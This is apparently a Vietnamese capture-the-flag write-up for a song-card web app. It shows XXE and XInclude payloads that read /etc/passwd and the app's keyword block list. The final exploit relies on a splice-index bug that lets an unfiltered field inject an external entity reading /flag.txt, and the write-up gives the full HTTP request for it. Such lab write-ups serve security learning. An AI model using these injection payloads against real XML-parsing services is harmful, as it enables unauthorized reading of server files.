![alt text](image.png)

Trước hết, ta đăng ký tài khoản để vào dashboard. Ta để ý thấy cookie có vẻ như là base64 đọc được
=> sửa lại cookie, chuyển user thành admin
![alt text](image-1.png)
=> Không thành công


![alt text](image-2.png)
trong code, ta nhận thấy giá trị input được chèn thẳng vào js
![alt text](image-3.png)
==> XXE

Test với payload: 
```
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
```

Ta được:
![alt text](image-4.png)

Lý do:
```
const forbiddenPatterns = [
    /<!/i, /SYSTEM/i, /ENTITY/i, /DOCTYPE/i, /xmlns/i,
    /xsi:/i, /schemaLocation/i, /noNamespaceSchemaLocation/i
];

const sanitizeInput = (input) => {
    if (!input || typeof input !== 'string') {
        return false;
    }

    for (const pattern of forbiddenPatterns) {
        if (pattern.test(input)) {
            return false;
        }
    }
    return true;
};
```

Ta dùng thử XInclude
```
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
```
Cũng không được:

![alt text](image-5.png)

Thử dùng xinclude ở phần thoughts:

![alt text](image-6.png)

Mấu chốt nằm ở đây:

```
app.post('/createSongCards', authenticateToken, async (req, res) => {
    try {
        var songs = Array.from(req.body);
        if (songs.length < 3) {
            return res.status(400).json({ error: 'You have to talk about at least 3 songs!' })
        }

        const userId = req.user.id;

        for (var i = 0; i < songs.length; i++) {
            const song = songs[i];

            if (!song.songName || !song.artist || !song.thoughts) {
                return res.status(400).json({ error: 'Missing required fields: songName, artist, thoughts' });
            }

            if (typeof (song.songName) !== 'string' || typeof (song.artist) !== 'string' || typeof (song.thoughts) !== 'string') {
                return res.status(400).json({ error: 'Fields should all be a string!' });
            }

            if (song.songName.length > 100 || song.artist.length > 100 || song.thoughts.length > 1_000) {
                return res.status(400).json({ error: 'Fields too long...' });
            }

            if (!sanitizeInput(song.songName) || !sanitizeInput(song.artist) || !sanitizeInput(song.thoughts)) {
                return res.status(400).json({ error: 'Try harder lmao' });
            }

            if (song.artist.toLowerCase().includes('drizzy') ||
                song.artist.toLowerCase().includes('drake')) {
                songs.splice(i, 1);
                continue;
            }
        }
```

app này prank người dùng bằng cách xóa song của 2 nghệ sĩ nhất định bằng splice, sau khi dùng splice, phần tử phía sau của mảng songs giảm xuống 1 bậc i, tuy nhiên i vẫn tăng!!!

```
        for (var song of songs) {
            const xml = `<?xml version="1.0" encoding="UTF-8"?>
                    <!DOCTYPE songCard [
                        <!ENTITY songName "${song.songName}">
                        <!ENTITY artist "${song.artist}">
                        <!ENTITY thoughts "${song.thoughts}">]>
                    <songCard>
                        <cardInfo>
                            <songName>&songName;</songName>
                            <artist>&artist;</artist>
                            <thoughts>&thoughts;</thoughts>
                            <createdAt>${new Date().toISOString()}</createdAt>
                        </cardInfo>
                        <metadata>
                            <version>1.0</version>
                            <format>XML</format>
                        </metadata>
                    </songCard>`;
```
=> payload:
```
&xxe;"> <!ENTITY xxe SYSTEM "file:///flag.txt
```

Chạy trên caido:
```
POST /createSongCards HTTP/1.1
Host: lvh.me:1337
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://lvh.me:1337/dashboard
Content-Type: application/json
Content-Length: 292
Origin: http://lvh.me:1337
Connection: keep-alive
Cookie: token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MywidXNlcm5hbWUiOiJhYmMiLCJyb2xlIjoidXNlciIsImlhdCI6MTc5NzkxODE5NCwiZXhwIjoxNzk4MDA0NTk0fQ.QS1xUmBY3KEn5lNo0HPnXAKJhYAVTs0GbHDv_ohKXms
Priority: u=0

[{"songName":"dsdasda","artist":"drake","thoughts":"asdsad"},{"songName":"&xxe;\"> <!ENTITY xxe SYSTEM \"file:///flag.txt","artist":"dasdasda","thoughts":"asdasd"},{"songName":"dasdasdads","artist":"ddasdsads","thoughts":"dasdadsad"}]
```

=> Có flag


Note: chạy docker local thì phải vào http://lvh.me:1337/